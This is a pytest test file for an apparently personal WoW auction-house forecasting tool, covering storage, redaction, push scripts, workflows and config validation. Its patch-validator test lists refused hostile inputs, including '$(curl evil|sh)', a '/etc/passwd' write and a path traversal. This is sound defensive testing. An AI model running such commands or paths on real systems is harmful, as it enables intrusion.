"""Ops hardening: storage limits, push protocol, validation, privacy, robustness (docs/DATA.md, docs/RUNBOOK.md)."""

from __future__ import annotations

import json
from datetime import datetime, timezone

import pandas as pd
import pytest

from wowgold.store import Store

REPO = __import__("pathlib").Path(__file__).resolve().parents[1]


def _store(tmp_path):
    return Store(tmp_path / "d", tmp_path / "c")


def test_scores_rotate_by_month_and_migrate_the_old_single_file(tmp_path):
    st = _store(tmp_path)
    old = [{"item": 1, "label": "+1d", "h_days": 1.0, "target": "2026-11-29T00:25:00+00:00", "made": "2026-11-28T00:25:00+00:00",
            "median": 100, "p10": 80, "p90": 120, "drivers": "raids-dec9:endgame_crafting", "actual": 110, "log_err": 0.09,
            "covered": True},
           {"item": 2, "label": "+7d", "h_days": 7.0, "target": "2026-12-03T00:25:00+00:00", "made": "2026-11-26T00:25:00+00:00",
            "median": 50, "p10": 40, "p90": 60, "actual": 45, "log_err": -0.1, "covered": True}]
    st.append_jsonl("learn/scores.jsonl", old)
    assert st.migrate_scores() == 2
    assert not (st.root / "learn" / "scores.jsonl").exists()
    assert sorted(p.name for p in (st.root / "learn" / "scores").glob("*.jsonl")) == ["2026-11.jsonl", "2026-12.jsonl"]
    rows = st.read_scores(months=3)
    assert len(rows) == 2 and "drivers" not in rows[0]          # compact: no driver strings
    st.append_scores([{**old[1], "target": "2026-12-05T00:00:00+00:00"}])
    assert len(st.read_scores(months=1)) == 2                  # December only
    assert st.migrate_scores() == 0


def test_the_storage_guard_flags_big_files(tmp_path):
    st = _store(tmp_path)
    (st.root / "learn").mkdir(parents=True, exist_ok=True)
    (st.root / "learn" / "big.jsonl").write_bytes(b"x" * 2048)
    (st.root / "small.json").write_text("{}", encoding="utf-8")
    big = st.large_files(warn_bytes=1024)
    assert big == [{"file": "learn/big.jsonl", "mb": 0.0}]
    assert st.size_bytes() >= 2048


def test_redact_hides_webhooks_tokens_and_ids():
    from wowgold.alerts import redact
    # fake credentials, assembled at runtime so no token-shaped string is ever committed (GitHub push protection)
    fake_bot = ".".join(["MTIzNDU2Nzg5MDEy" + "MzQ1Njc4", "GAb" + "CdE", "abcdefghijklmnop" + "qrstuvwxyz0123"])
    fake_pat = "ghp" + "_" + "abcdefghijklmnopqrstuvwxyz0123"
    leak = ("ConnectionError: HTTPSConnectionPool(host='discord.com', port=443): Max retries exceeded with url: "
            "/api/webhooks/123456789012345678/AbCdEf-gh_ij (Caused by ...) GET /channels/123456789012345678/messages "
            f"token {fake_pat} Authorization: Bot {fake_bot}")
    out = redact(leak)
    for secret in ("AbCdEf-gh_ij", "123456789012345678", fake_pat, "GAb" + "CdE"):
        assert secret not in out
    assert "<redacted>" in out and "discord.com" in out


def test_webhook_errors_never_reach_the_log(caplog, monkeypatch, tmp_path):
    import requests

    from wowgold import alerts

    class S(dict):
        def get(self, k, d=None):
            return d

    def boom(*a, **k):
        raise requests.ConnectionError("Max retries exceeded with url: /api/webhooks/1234567890/SECRET_TOKEN_PART")

    monkeypatch.setattr(alerts.requests, "post", boom)
    monkeypatch.setattr(alerts.time, "sleep", lambda s: None)
    d = alerts.Discord(_store(tmp_path), S(), webhook="https://discord.com/api/webhooks/1234567890/SECRET_TOKEN_PART")
    with caplog.at_level("WARNING"):
        assert d.post({"content": "x"}) is False
    assert "SECRET_TOKEN_PART" not in caplog.text and "ConnectionError" in caplog.text


def test_research_patches_are_validated(tmp_path):
    import shutil

    from wowgold.research import _apply_op, patch_summary, validate_external, validate_op

    repo = tmp_path / "repo"
    shutil.copytree(REPO / "config", repo / "config")
    bad = [
        {"op": "set", "file": "/etc/passwd", "path": "x", "value": 1},
        {"op": "set", "file": "config/../../evil.yaml", "path": "x", "value": 1},
        {"op": "set", "file": "config/settings.yaml", "path": "capital.play_money.budget_gold", "value": 1000},
        {"op": "set", "file": "config/settings.yaml", "path": "capital.reserve_goals", "value": []},
        {"op": "set", "file": "config/priors.yaml", "path": "a..b", "value": 1},
        {"op": "exec", "cmd": "$(curl evil|sh)"},
        {"op": "calendar_set", "id": "raids-dec9", "field": "__class__", "value": 1},
    ]
    for op in bad:
        assert validate_op(op, repo), op
        with pytest.raises(ValueError, match="refused|unknown"):
            _apply_op(repo, op)
    # a value of the wrong type for an existing key is refused too (a string where a number was)
    with pytest.raises(ValueError, match="refused"):
        _apply_op(repo, {"op": "set", "file": "config/priors.yaml", "path": "lifecycle_drift_per_week.default", "value": "fast"})
    good = {"op": "set", "file": "config/priors.yaml", "path": "lifecycle_drift_per_week.default", "value": 0.01, "old": 0.0}
    assert validate_op(good, repo) is None
    _apply_op(repo, good)
    assert "priors lifecycle_drift_per_week.default: 0.0 → 0.01" == patch_summary(good)
    ok, problems = validate_external([
        {"title": "Hotfix lowers Arcane Crystal cap", "summary": "s", "confidence": 0.6, "impact": "medium", "patch": [good]},
        {"title": "Sneaky", "summary": "s", "confidence": 0.9, "impact": "high",
         "patch": [{"op": "set", "file": "config/settings.yaml", "path": "capital.play_money.budget_gold", "value": 900}]},
        "not a finding",
    ], repo)
    assert [f["title"] for f in ok] == ["Hotfix lowers Arcane Crystal cap"] and len(problems) == 2


def test_a_patch_cannot_replace_the_section_that_holds_the_owners_rules(tmp_path):
    """`set capital` would swap the mount reserve and the play money wholesale (and config check can't tell: the new
    values are well-typed), so a path that holds a protected rule is refused like the rule itself."""
    import shutil

    from wowgold.research import _apply_op, validate_external, validate_op

    repo = tmp_path / "repo"
    shutil.copytree(REPO / "config", repo / "config")
    before = (repo / "config" / "settings.yaml").read_bytes()
    takeover = {"reserve_goals": [{"id": "riding40", "name": "Riding", "gold": 0}],
                "play_money": {"budget_gold": 1000, "max_per_bet_gold": 1000, "max_wild_fraction": 1}}
    for value in (takeover, {}, None):
        op = {"op": "set", "file": "config/settings.yaml", "path": "capital", "value": value}
        assert validate_op(op, repo) and "owner's rules" in validate_op(op, repo)
        with pytest.raises(ValueError, match="refused"):
            _apply_op(repo, op)
    assert (repo / "config" / "settings.yaml").read_bytes() == before
    ok, problems = validate_external([{"title": "Bank alts change the reserve", "summary": "s", "confidence": 0.9,
                                       "impact": "high", "patch": [{"op": "set", "file": "config/settings.yaml",
                                                                    "path": "capital", "value": takeover}]}], repo)
    assert ok == [] and len(problems) == 1
    # siblings of the rules stay changeable, and the same name in another file is not the owner's rule
    assert validate_op({"op": "set", "file": "config/settings.yaml", "path": "capitalist", "value": 1}, repo) is None
    assert validate_op({"op": "set", "file": "config/priors.yaml", "path": "capital", "value": 1}, repo) is None


def test_an_accepted_finding_is_all_or_nothing(tmp_path):
    """A finding whose second op is refused leaves no trace of its first in config/ (the workflows commit config/
    after an apply, so a half-applied finding would reach main while the owner is told it failed)."""
    import shutil

    from wowgold.research import _yaml, apply_update, load_update

    repo = tmp_path / "repo"
    shutil.copytree(REPO / "config", repo / "config")
    (repo / "research" / "updates").mkdir(parents=True)
    before = {p.name: p.read_bytes() for p in (repo / "config").glob("*.yaml")}
    good = {"op": "set", "file": "config/priors.yaml", "path": "lifecycle_drift_per_week.default", "value": 0.01}
    new_file = {"op": "scout_add", "file": "config/scout_wagers.yaml", "wager": {"id": "w1", "item": "Small Egg"}}
    broken = {"op": "scout_set", "file": "config/scout_wagers.yaml", "id": "no-such-wager", "field": "status",
              "value": "done"}
    doc = {"created": "2026-11-28T16:00:00+00:00", "trigger": "manual", "findings": [
        {"id": "R20261128-1600-01", "type": "external", "title": "Half good", "summary": "s", "evidence": {},
         "confidence": 0.5, "impact": "low", "status": "pending", "patch": [good, new_file, broken]},
        {"id": "R20261128-1600-02", "type": "external", "title": "Fine", "summary": "s", "evidence": {},
         "confidence": 0.5, "impact": "low", "status": "pending", "patch": [{"op": "note", "text": "ok"}]}]}
    upd = repo / "research" / "updates" / "20261128-1600.yaml"
    with upd.open("w", encoding="utf-8") as fh:
        _yaml.dump(doc, fh)
    (repo / "config" / "scout_wagers.yaml").unlink(missing_ok=True)
    before.pop("scout_wagers.yaml", None)
    res = apply_update(repo, upd, ["R20261128-1600-01", "R20261128-1600-02"], [])
    assert res["applied"] == ["R20261128-1600-02"] and len(res["errors"]) == 1
    after = {p.name: p.read_bytes() for p in (repo / "config").glob("*.yaml")}
    assert after == before                                   # priors untouched, no scout_wagers.yaml left behind
    status = {f["id"]: f["status"] for f in load_update(upd)["findings"]}
    assert status == {"R20261128-1600-01": "error", "R20261128-1600-02": "accepted"}


def test_config_check_and_site_check(tmp_path):
    import shutil

    from wowgold.config import Paths
    from wowgold.configcheck import check, check_site

    repo = tmp_path / "repo"
    shutil.copytree(REPO / "config", repo / "config")
    paths = Paths(repo=repo, data=tmp_path / "d", cache=tmp_path / "c", site_out=tmp_path / "s")
    assert check(paths) == []
    cfg = repo / "config" / "settings.yaml"
    cfg.write_text(cfg.read_text(encoding="utf-8").replace("budget_gold: 25", "budget_gold: lots"), encoding="utf-8")
    assert any("budget_gold" in e for e in check(paths))
    (repo / "config" / "priors.yaml").write_text("event_types: [unclosed", encoding="utf-8")
    assert any("priors.yaml" in e for e in check(paths))
    site = tmp_path / "site"
    assert check_site(site)                                  # empty: never deploy it
    for rel, text in (("index.html", "<html>"), ("app.js", "x"), ("data/plan.json", "{}"), ("data/summary.json", "{}"),
                      ("addon/WowGold_Data.lua", "-- Generated by wowgold\\nWowGoldData = {}")):
        (site / rel).parent.mkdir(parents=True, exist_ok=True)
        (site / rel).write_text(text, encoding="utf-8")
    assert check_site(site) == []
    (site / "data" / "plan.json").write_text("{broken", encoding="utf-8")
    assert check_site(site) == ["data/plan.json isn't valid JSON (Expecting property name enclosed in double quotes: line 1 column 2 (char 1))"]


def test_a_note_in_the_tag_field_is_a_note_and_the_config_check_names_it(tmp_path):
    # Dec 6, 2026: "Fel Crystal | Forever scarce (60); Mister Graphed 50g" put tags such as "Mister", "(60);" and "50g"
    # on the market page: a field with anything but tag words in it is the note, and the check says so
    import shutil

    from wowgold.config import Paths
    from wowgold.configcheck import check
    from wowgold.universe import Universe

    repo = tmp_path / "repo"
    shutil.copytree(REPO / "config", repo / "config")
    paths = Paths(repo=repo, data=tmp_path / "d", cache=tmp_path / "c", site_out=tmp_path / "s")
    uni = repo / "config" / "universe.yaml"
    text = uni.read_text(encoding="utf-8")
    good = '"Fel Crystal | | Forever scarce (60); Mister Graphed 50g"'
    assert good in text and check(paths) == []
    uni.write_text(text.replace(good, '"Fel Crystal | Forever scarce (60); Mister Graphed 50g"'), encoding="utf-8")
    u = Universe.load(uni)
    fel = u.by_name["fel crystal"]
    assert fel.tags == {"scarce_material", "endgame_crafting", "early_premium"}     # the group's tags, nothing else
    assert fel.note == "Forever scarce (60); Mister Graphed 50g"
    assert [e for e in check(paths) if "Fel Crystal" in e and "not a list of tags" in e]
    # every curated tag is one lowercase word
    assert all(t.replace("_", "").isalnum() and t == t.lower() for e in Universe.load(REPO / "config" / "universe.yaml").entries
               for t in e.tags)


def test_a_broken_config_leaves_a_reason_not_an_empty_site(tmp_path, monkeypatch):
    from wowgold import pipeline

    monkeypatch.setenv("WOWGOLD_DATA", str(tmp_path / "d"))
    monkeypatch.setenv("WOWGOLD_CACHE", str(tmp_path / "c"))
    monkeypatch.setenv("WOWGOLD_SITE_OUT", str(tmp_path / "s"))
    monkeypatch.delenv("DISCORD_WEBHOOK_URL", raising=False)

    def broken(*a, **k):
        raise ValueError("could not convert string to float: 'lots'")

    monkeypatch.setattr(pipeline, "load_context", broken)
    with pytest.raises(pipeline.FatalError):
        pipeline.run(collect=False, alerts=False)
    h = json.loads((tmp_path / "d" / "state" / "health.json").read_text(encoding="utf-8"))
    assert h["fatal"] is True and "couldn't start" in h["errors"][0] and "lots" in h["errors"][0]
    from wowgold.configcheck import check_site
    assert check_site(tmp_path / "s")           # nothing built: the deploy step refuses it


def test_degraded_steps_reach_the_plan():
    from wowgold.pipeline import degraded

    class C:
        health = {"steps": {"forecast": {"ok": False}, "bets": {"ok": True}, "wagers": {"ok": False}}}

    assert degraded(C()) == ["forecast", "wagers"]


# ----------------------------------------------------------------------------- the push protocol (F03)
SCRIPT = REPO / ".github" / "scripts" / "commit-push.sh"


def _git(cwd, *args):
    import subprocess
    return subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True, check=False, encoding="utf-8")


def _repos(tmp_path):
    remote = tmp_path / "remote.git"
    _git(tmp_path, "init", "-q", "--bare", "-b", "data", str(remote))
    seed = tmp_path / "seed"
    _git(tmp_path, "clone", "-q", str(remote), str(seed))
    for k, v in (("user.name", "t"), ("user.email", "t@example.org")):
        _git(seed, "config", k, v)
    (seed / "f.txt").write_text("base\n", encoding="utf-8")
    _git(seed, "checkout", "-q", "-b", "data")
    _git(seed, "add", "-A")
    _git(seed, "commit", "-qm", "base")
    _git(seed, "push", "-q", "origin", "data")
    a, b = tmp_path / "a", tmp_path / "b"
    for c in (a, b):
        _git(tmp_path, "clone", "-q", "-b", "data", str(remote), str(c))
        for k, v in (("user.name", "t"), ("user.email", "t@example.org")):
            _git(c, "config", k, v)
    return remote, a, b


def _push(cwd, *extra):
    import subprocess
    return subprocess.run(["bash", str(SCRIPT), "-C", str(cwd), "-b", "data", "-m", "bot", *extra],
                          capture_output=True, text=True, encoding="utf-8")


def _remote_log(remote):
    return _git(remote, "log", "--format=%s", "data").stdout.split()


def test_a_conflicting_push_fails_loudly_instead_of_vanishing(tmp_path):
    remote, a, b = _repos(tmp_path)
    (b / "f.txt").write_text("other\n", encoding="utf-8")
    _git(b, "commit", "-qam", "other")
    _git(b, "push", "-q", "origin", "data")
    (a / "f.txt").write_text("mine\n", encoding="utf-8")
    r = _push(a)
    assert r.returncode == 1 and "NOT pushed" in r.stdout
    assert _remote_log(remote) == ["other", "base"]
    assert not (a / ".git" / "rebase-merge").exists() and not (a / ".git" / "rebase-apply").exists()


def test_a_conflict_is_regenerated_on_top_of_the_remote(tmp_path):
    remote, a, b = _repos(tmp_path)
    (b / "f.txt").write_text("other\n", encoding="utf-8")
    _git(b, "commit", "-qam", "other")
    _git(b, "push", "-q", "origin", "data")
    (a / "f.txt").write_text("mine\n", encoding="utf-8")
    r = _push(a, "-r", "echo regenerated >> f.txt")
    assert r.returncode == 0, r.stdout + r.stderr
    assert _remote_log(remote) == ["bot", "other", "base"]
    assert _git(remote, "show", "data:f.txt").stdout == "other\nregenerated\n"


def test_concurrent_changes_to_other_files_rebase_and_push(tmp_path):
    remote, a, b = _repos(tmp_path)
    (b / "g.txt").write_text("b\n", encoding="utf-8")
    _git(b, "add", "-A")
    _git(b, "commit", "-qm", "other")
    _git(b, "push", "-q", "origin", "data")
    (a / "h.txt").write_text("a\n", encoding="utf-8")
    r = _push(a)
    assert r.returncode == 0 and _remote_log(remote) == ["bot", "other", "base"]
    assert _push(a).stdout.strip() == "nothing to commit"


def test_timestamp_only_changes_are_not_committed(tmp_path):
    remote, a, b = _repos(tmp_path)
    (a / "state").mkdir()
    (a / "state" / "health.json").write_text('{"finished": "now"}', encoding="utf-8")
    r = _push(a, "-i", "state/health.json")
    assert r.returncode == 0 and "nothing to commit" in r.stdout and _remote_log(remote) == ["base"]
    (a / "f.txt").write_text("new data\n", encoding="utf-8")
    r = _push(a, "-i", "state/health.json")
    assert r.returncode == 0 and _remote_log(remote) == ["bot", "base"]
    assert "state/health.json" in _git(remote, "show", "--name-only", "--format=", "data").stdout   # rides along


# ----------------------------------------------------------------------------- workflows (static checks)
def _workflows():
    import yaml
    return {p.name: yaml.safe_load(p.read_text(encoding="utf-8")) for p in (REPO / ".github" / "workflows").glob("*.yml")}


def test_workflows_pin_actions_share_the_writer_queue_and_keep_inputs_out_of_scripts():
    import re
    wfs = _workflows()
    writers = {"collect.yml", "discord.yml", "research.yml", "research-apply.yml"}
    for name, wf in wfs.items():
        if name in writers:
            assert wf["concurrency"] == {"group": "data-writer", "queue": "max", "cancel-in-progress": False}, name
        for job in wf["jobs"].values():
            for step in job.get("steps", []):
                if "uses" in step:
                    assert re.fullmatch(r"[\w.-]+/[\w.-]+(/[\w.-]+)?@[0-9a-f]{40}", step["uses"]), (name, step["uses"])
                run = step.get("run") or ""
                assert "${{ github.event." not in run and "${{ steps." not in run, (name, step.get("name"))
                assert "pull -q --rebase" not in run and "push -q origin HEAD" not in run, (name, step.get("name"))
    assert wfs["ci.yml"]["permissions"] == {"contents": "read"}
    collect = wfs["collect.yml"]
    assert collect["permissions"] == {"contents": "read"}
    assert collect["jobs"]["deploy"]["permissions"] == {"pages": "write", "id-token": "write"}
    assert "environment" not in collect["jobs"]["run"]        # an approval rule on Pages can't stop collection


def test_a_run_that_closes_a_market_day_saves_its_cache(tmp_path):
    """Nov 30: the first run after 10:00 UTC closed Nov 29 for all seven houses and found no new snapshot, so its
    cache was not saved; the 10:17 run closed the same day again and so did the first snapshot of the new day."""
    import os
    import re
    import subprocess
    import sys

    steps = {s.get("name"): s for s in _workflows()["collect.yml"]["jobs"]["run"]["steps"]}
    script = re.search(r"<<'EOF' >> \"\$GITHUB_OUTPUT\"\n(.*?)\nEOF", steps["Collect"]["run"], re.S).group(1)
    (tmp_path / "state").mkdir()

    def outputs(health):
        (tmp_path / "state" / "health.json").write_text(json.dumps(health), encoding="utf-8")
        r = subprocess.run([sys.executable, "-c", script], env={**os.environ, "WOWGOLD_DATA": str(tmp_path)},
                           capture_output=True, text=True, check=True, encoding="utf-8")
        return dict(line.split("=", 1) for line in r.stdout.split())

    same = {"houses": [{"house": 114, "status": "unchanged"}]}
    assert outputs({"collect": same}) == {"new_snapshot": "false", "save_cache": "false"}
    assert outputs({"collect": same, "days_closed": {"114": ["2026-11-29"]}}) == {"new_snapshot": "false", "save_cache": "true"}
    assert outputs({"collect": {"houses": [{"house": 114, "status": "ok"}]}}) == {"new_snapshot": "true", "save_cache": "true"}
    assert outputs({"collect": "skipped: BLIZZARD_CLIENT_ID/SECRET not set"}) == {"new_snapshot": "false", "save_cache": "false"}
    assert steps["Save run cache"]["if"] == "always() && steps.collect.outputs.save_cache == 'true'"
    assert steps["Prune old caches"]["if"] == "steps.collect.outputs.save_cache == 'true'"


# ----------------------------------------------------------------------------- storage schema (F09, F10, F13, F20)
def test_sales_per_day_divide_by_the_hours_measured():
    from wowgold.analytics import market_view

    ts = pd.date_range("2026-11-20T00:00Z", periods=8, freq="h").tolist()
    ts += pd.date_range("2026-11-20T12:00Z", periods=4, freq="4h").tolist()     # the Mac slept: 4-hour gaps
    rows = []
    for i, t in enumerate(ts):
        gap = -1 if i == 0 else (1.0 if i < 8 else 4.0)
        sold = -1 if i == 0 else int(10 * gap)                                   # 10 sold an hour, all day
        rows.append({"ts": t, "item": 1, "n": 5, "qty": 100, "min": 90, "mkt": 100, "p10": 95, "p25": 97, "p50": 100,
                     "d5": 10, "d10": 20, "d25": 50, "cost10": 900, "sold_lo": sold, "sold_hi": sold, "new_qty": 0,
                     "gap_h": gap})
    v = market_view(pd.DataFrame(rows))
    assert abs(float(v.loc[1, "sold_day_lo"]) - 240) < 1e-6      # not 23 rows x... (counting rows gave 462)


def test_old_files_upgrade_in_place_and_a_torn_line_costs_only_itself(tmp_path):
    st = _store(tmp_path)
    p = st.root / "daily" / "114" / "2026-11.csv"
    p.parent.mkdir(parents=True)
    old_cols = "day,item,obs,min_low,mkt_avg,mkt_last,p50_avg,qty_avg,qty_max,n_avg,sold_lo,sold_hi,new_qty"
    p.write_text(old_cols + "\n2026-11-27,1,24,90,100,100,100,50,60,5,10,12,3\n2026-11-27,2,24,90,100,100,1", encoding="utf-8")  # torn
    from wowgold.store import DAILY_COLUMNS
    new = pd.DataFrame([{**{c: 0 for c in DAILY_COLUMNS}, "day": "2026-11-28", "item": 1, "min_med": 95, "hours_covered": 23}])
    st.append_daily(114, new)
    assert p.read_text(encoding="utf-8").splitlines()[0] == ",".join(DAILY_COLUMNS)
    d = st.load_daily(114)
    assert len(d) == 2 and d.set_index("day").loc["2026-11-28", "min_med"] == 95
    assert pd.isna(d.set_index("day").loc["2026-11-27", "min_med"])
    assert any("torn" in w for w in st.warnings)


def test_a_half_empty_snapshot_is_suspect_not_a_wave_of_sales():
    from wowgold.collect import suspect_reason

    prev = {"n_items": 40_000, "n_comm": 12_000}
    assert suspect_reason(0, 12_000, prev) == "item auctions missing or empty (had 40000)"
    assert suspect_reason(39_000, None, prev).startswith("commodities missing")
    assert suspect_reason(15_000, 12_000, prev) == "item auctions fell from 40000 to 15000"
    assert suspect_reason(38_000, 11_000, prev) is None
    assert suspect_reason(10, 10, {}) is None                  # no history yet: nothing to compare


def test_daily_rows_come_from_the_archive_with_coverage(tmp_path):
    from wowgold.store import hourly_rows

    st = _store(tmp_path)
    stats = pd.DataFrame({"n": [3], "qty": [100], "min": [90], "mkt": [100], "p10": [95], "p25": [97], "p50": [100],
                          "d5": [10], "d10": [20], "d25": [40], "cost10": [900]}, index=pd.Index([7], name="item"))
    sales = pd.DataFrame({"sold_lo": [5, 3], "sold_hi": [6, 3], "new_qty": [1, 0]}, index=pd.Index([7, 8], name="item"))
    t0 = datetime(2026, 11, 28, 11, 0, tzinfo=timezone.utc)
    st.append_archive_rows(114, "2026-11-28", hourly_rows(stats, None, t0, None, sold_out=True))
    for i in range(1, 4):
        st.append_archive_rows(114, "2026-11-28", hourly_rows(stats.assign(min=90 + i), sales, t0 + pd.Timedelta(hours=i), 1.0, sold_out=True))
    assert st.close_days(114, "2026-11-28") == []             # still today
    rows = st.close_days(114, "2026-11-29")[0].set_index("item")
    assert rows.loc[7, "obs"] == 4 and rows.loc[7, "hours_covered"] == 3.0 and rows.loc[7, "sold_lo"] == 15
    assert rows.loc[7, "min_low"] == 90 and rows.loc[7, "min_med"] == 92 and rows.loc[7, "d25_avg"] == 40
    assert rows.loc[8, "sold_lo"] == 9 and rows.loc[8, "obs"] == 0              # sold out: its sales still count
    assert st.close_days(114, "2026-11-29") == []              # closed once
    # these sales carried no "certain" part (an estimate from before the column): the day says unknown, not zero
    assert rows.loc[7, "sold_sure"] == -1


def test_certain_sales_reach_the_hourly_and_daily_rows_and_an_older_archive_stays_readable(tmp_path):
    """sold_sure joined the hourly schema on Nov 29, 2026. A day's archive is appended to without its header, so
    rows written under the new schema into a file started under the old one would have one field too many and the
    reader would skip them: a day's sales lost. Rows go under the header the file was started with."""
    import gzip

    from wowgold.store import HOURLY_COLUMNS, hourly_rows

    st = _store(tmp_path)
    stats = pd.DataFrame({"n": [3], "qty": [100], "min": [90], "mkt": [100], "p10": [95], "p25": [97], "p50": [100],
                          "d5": [10], "d10": [20], "d25": [40], "cost10": [900]}, index=pd.Index([7], name="item"))
    sales = pd.DataFrame({"sold_lo": [5], "sold_hi": [6], "new_qty": [1], "cancel_qty": [0], "sold_sure": [2]},
                         index=pd.Index([7], name="item"))
    t0 = datetime(2026, 11, 29, 11, 0, tzinfo=timezone.utc)
    h = hourly_rows(stats, sales, t0, 1.0)
    assert list(h.columns) == HOURLY_COLUMNS and HOURLY_COLUMNS[-1] == "sold_sure" and h.loc[0, "sold_sure"] == 2
    assert hourly_rows(stats, None, t0, None).loc[0, "sold_sure"] == -1          # no diff: unknown
    # a new day: the certain sales add up into the daily row
    for i in range(3):
        st.append_archive_rows(114, "2026-11-29", hourly_rows(stats, sales, t0 + pd.Timedelta(hours=i), 1.0, sold_out=True))
    day = st.close_days(114, "2026-11-30")[0].set_index("item")
    assert (day.loc[7, "sold_lo"], day.loc[7, "sold_sure"]) == (15, 6)
    # a day whose archive was started before the column existed: later rows keep its 17 fields, none is skipped
    old = st.archive_path(114, "2026-11-30")
    with gzip.open(old, "wt", encoding="utf-8") as f:
        f.write(",".join(HOURLY_COLUMNS[:-1]) + "\n" + "2026-11-30T10:26Z,7,3,100,90,100,95,97,100,10,20,40,900,4,4,0,1.0\n")
    st.append_archive_rows(114, "2026-11-30", hourly_rows(stats, sales, t0 + pd.Timedelta(days=1), 1.0, sold_out=True))
    back = pd.read_csv(old, compression="gzip", on_bad_lines="skip")
    assert len(back) == 2 and "sold_sure" not in back and list(back["sold_lo"]) == [4, 5]
    late = st.close_days(114, "2026-12-01")[0].set_index("item")
    assert (late.loc[7, "sold_lo"], late.loc[7, "sold_sure"]) == (9, -1)


def test_old_double_logged_sales_are_repaired_when_read():
    from wowgold.ledger import normalize_events

    rows = [
        {"c": "Edgarr", "e": "sold", "subject": "Auction successful: Kingsblood (2)", "t": 1795839713, "net": 277,
         "cut": 13, "deposit": 12, "gross": 2, "qty": 0, "invoice": "seller"},
        {"c": "Edgarr", "e": "sold", "subject": "Auction successful: Kingsblood (2)", "t": 1795839717, "net": 0,
         "cut": 13, "deposit": 12, "gross": 2, "qty": 0, "invoice": "seller"},
        {"c": "Edgarr", "e": "sold", "subject": "Auction successful: Heavy Leather", "t": 1795839713, "net": 234,
         "cut": 10, "deposit": 30, "gross": 1, "qty": 0, "invoice": "seller"},
        {"c": "Edgarr", "e": "buy", "item": 4375, "qty": 40, "unit": 550, "t": 1795839000},
    ]
    df = normalize_events(pd.DataFrame(rows))
    sold = df[df["e"] == "sold"].set_index("subject")
    assert len(sold) == 2                                                     # the net-0 twin is gone
    assert sold.loc["Auction successful: Kingsblood (2)", "qty"] == 2
    assert sold.loc["Auction successful: Kingsblood (2)", "gross"] == 277 + 13 - 12
    assert sold.loc["Auction successful: Heavy Leather", "qty"] == 1
    assert df[df["e"] == "buy"]["qty"].iloc[0] == 40


def test_old_account_aliases_are_scrubbed(tmp_path):
    from wowgold.ledger import scrub_aliases

    st = _store(tmp_path)
    st.append_jsonl("ledger/events/2026-11.jsonl", [{"account": "acct-578a5f92", "e": "sold", "t": 1, "key": "k1"},
                                                    {"account": "auctionator", "e": "post", "t": 2, "key": "k2"}])
    st.write_json("ledger/inventory.json", {"chars": {"Edgarr": {"account": "acct-578a5f92", "money": 5}}})
    assert scrub_aliases(st) == 2
    rows = st.read_jsonl("ledger/events/2026-11.jsonl")
    assert "account" not in rows[0] and rows[1]["account"] == "auctionator"
    assert "account" not in st.read_json("ledger/inventory.json")["chars"]["Edgarr"]
    assert scrub_aliases(st) == 0
    assert "acct-578a5f92" not in "".join(p.read_text(encoding="utf-8") for p in st.root.rglob("*.json*"))


def test_coverage_line_for_the_brief(tmp_path):
    from wowgold.pipeline import coverage

    class C:
        pass

    c = C()
    c.now = datetime(2026, 11, 28, 12, 0, tzinfo=timezone.utc)
    c.hourly = pd.DataFrame({"ts": pd.date_range("2026-11-27T13:00Z", periods=23, freq="h"), "item": 1})
    c.health = {"errors": [], "collect": {"houses": [{"status": "ok"}] * 6 + [{"status": "error"}]}}
    c.store = _store(tmp_path)
    cov = coverage(c)
    assert cov["text"] == "23/24 snapshots · 6/7 houses · 0 errors · data 0 MB"


def test_retention_keeps_the_tree_bounded_and_loaders_still_read_it(tmp_path):
    st = _store(tmp_path)
    for day in ("2026-09-01", "2026-11-27"):
        p = st.root / "hourly" / "114" / day[:7] / f"{day}.csv"
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text("ts,item\n", encoding="utf-8")
    from wowgold.store import DAILY_COLUMNS
    rows = pd.DataFrame([{**{c: 1 for c in DAILY_COLUMNS}, "day": "2026-10-15", "item": 5},
                         {**{c: 1 for c in DAILY_COLUMNS}, "day": "2026-11-27", "item": 5}])
    st.append_daily(114, rows)
    st.append_jsonl("learn/forecasts/2026-07.jsonl", [{"item": 1}])
    st.append_jsonl("learn/forecasts/2026-11.jsonl", [{"item": 2}])
    rep = st.apply_retention("2026-11-28", hourly_keep_days=60)
    assert rep == {"hourly_removed": 1, "gzipped": 2}
    assert not (st.root / "hourly" / "114" / "2026-09").exists()
    assert (st.root / "daily" / "114" / "2026-10.csv.gz").exists() and (st.root / "daily" / "114" / "2026-11.csv").exists()
    d = st.load_daily(114)
    assert sorted(d["day"]) == ["2026-10-15", "2026-11-27"]
    assert [r["item"] for r in st.read_monthly("learn/forecasts", months=3)] == [1, 2]
    st.append_daily(114, rows.iloc[:1].assign(item=6))         # a late row for a closed month
    assert len(st.load_daily(114)) == 3
    assert st.apply_retention("2026-11-28") == {"hourly_removed": 0, "gzipped": 0}


def test_a_closed_month_of_forecasts_is_gzipped_and_still_scored_and_read_the_same(tmp_path):
    """learn/forecasts/YYYY-MM.jsonl (~34 MB a month) is gzipped once the month is over (the 3rd, like daily rows):
    scoring, the Arena's forecast matrix and read_monthly see the same rows before and after, and a late append
    beside the .gz is folded in, never written over."""
    from wowgold.forecast import score_forecasts
    from wowgold.lab.arena import load_forecasts

    def build(root):
        st = _store(root)
        st.append_jsonl("learn/forecasts/2026-11.jsonl", [
            {"item": 1, "target": "2026-12-01T12:00:00+00:00", "median": 100, "p10": 80, "p90": 130, "label": "+3d",
             "made": "2026-11-28T12:00:00+00:00"},
            {"item": 2, "target": "2026-12-01T12:00:00+00:00", "median": 50, "p10": 40, "p90": 60, "label": "+3d",
             "made": "2026-11-28T12:00:00+00:00"}])
        st.append_jsonl("learn/forecasts/2026-12.jsonl", [
            {"item": 1, "target": "2026-12-02T12:00:00+00:00", "median": 105, "p10": 85, "p90": 125, "label": "+1d",
             "made": "2026-12-01T12:00:00+00:00"}])
        st.append_jsonl("learn/forecasts_v2/2026-11.jsonl", [{"item": 3}])
        st.append_jsonl("learn/scores_v3/2026-11.jsonl", [{"item": 4, "target": "2026-11-30T12:00:00+00:00"}])
        st.append_jsonl("learn/scores_v3/2026-12.jsonl", [{"item": 5, "target": "2026-12-01T12:00:00+00:00"}])
        st.write_json("state/scored_until.json", {"until": "2026-11-30T00:00:00+00:00"})
        return st

    plain, rolled = build(tmp_path / "a"), build(tmp_path / "b")
    assert rolled.apply_retention("2026-12-02")["gzipped"] == 0      # the 2nd: the month's last day may still close
    assert rolled.apply_retention("2026-12-03")["gzipped"] == 3
    f = rolled.root / "learn" / "forecasts"
